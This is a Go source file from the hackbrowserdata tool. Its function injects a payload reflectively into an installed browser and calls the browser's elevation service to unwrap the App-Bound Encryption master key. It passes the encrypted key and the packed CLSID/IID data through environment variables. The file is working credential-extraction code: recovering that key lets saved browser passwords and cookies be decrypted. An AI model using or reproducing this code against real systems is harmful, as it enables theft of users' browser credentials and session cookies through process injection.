//go:build windows

package abe

import (
	"encoding/base64"
	"encoding/binary"
	"fmt"

	"golang.org/x/sys/windows"

	"github.com/moond4rk/hackbrowserdata/internal/abe/injector"
	"github.com/moond4rk/hackbrowserdata/internal/abe/payload"
	"github.com/moond4rk/hackbrowserdata/internal/log"
	"github.com/moond4rk/hackbrowserdata/internal/winapi"
)

const (
	envEncKeyB64 = "HBD_ABE_ENC_B64"
	envElevator  = "HBD_ABE_IDS"
)

// DecryptKey asks installation's elevation service to unwrap encryptedKey by injecting the payload into the browser.
func DecryptKey(encryptedKey []byte, installation *Installation) ([]byte, error) {
	packedElevator, err := packElevator(installation.Elevator)
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	pl, err := payload.Get()
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	exePath, err := winapi.ExecutablePath(installation.ExecutableName, installation.ExecutablePaths)
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	env := map[string]string{
		envEncKeyB64: base64.StdEncoding.EncodeToString(encryptedKey),
		envElevator:  base64.StdEncoding.EncodeToString(packedElevator),
	}

	key, err := injector.Inject(exePath, pl, env)
	if err != nil {
		return nil, fmt.Errorf("abe: inject into %s: %w", exePath, err)
	}
	log.Debugf("abe: retrieved %s master key via reflective injection", installation.ExecutableName)
	return key, nil
}

// packElevator writes the HBD_ABE_IDS blob that ParseElevator in abe_extractor.c reads: slot, count, CLSID, IIDs.
func packElevator(e Elevator) ([]byte, error) {
	clsid, err := windows.GUIDFromString(e.CLSID)
	if err != nil {
		return nil, fmt.Errorf("elevator CLSID %q: %w", e.CLSID, err)
	}
	if len(e.IIDs) == 0 {
		return nil, fmt.Errorf("elevator %q has no IIDs", e.CLSID)
	}
	blob := []byte{e.Slot, byte(len(e.IIDs))}
	blob = append(blob, guidBytes(clsid)...)
	for _, s := range e.IIDs {
		iid, err := windows.GUIDFromString(s)
		if err != nil {
			return nil, fmt.Errorf("elevator IID %q: %w", s, err)
		}
		blob = append(blob, guidBytes(iid)...)
	}
	return blob, nil
}

// guidBytes uses the in-memory GUID layout, so the payload copies it straight into a GUID.
func guidBytes(g windows.GUID) []byte {
	b := make([]byte, 16)
	binary.LittleEndian.PutUint32(b[0:], g.Data1)
	binary.LittleEndian.PutUint16(b[4:], g.Data2)
	binary.LittleEndian.PutUint16(b[6:], g.Data3)
	copy(b[8:], g.Data4[:])
	return b
}
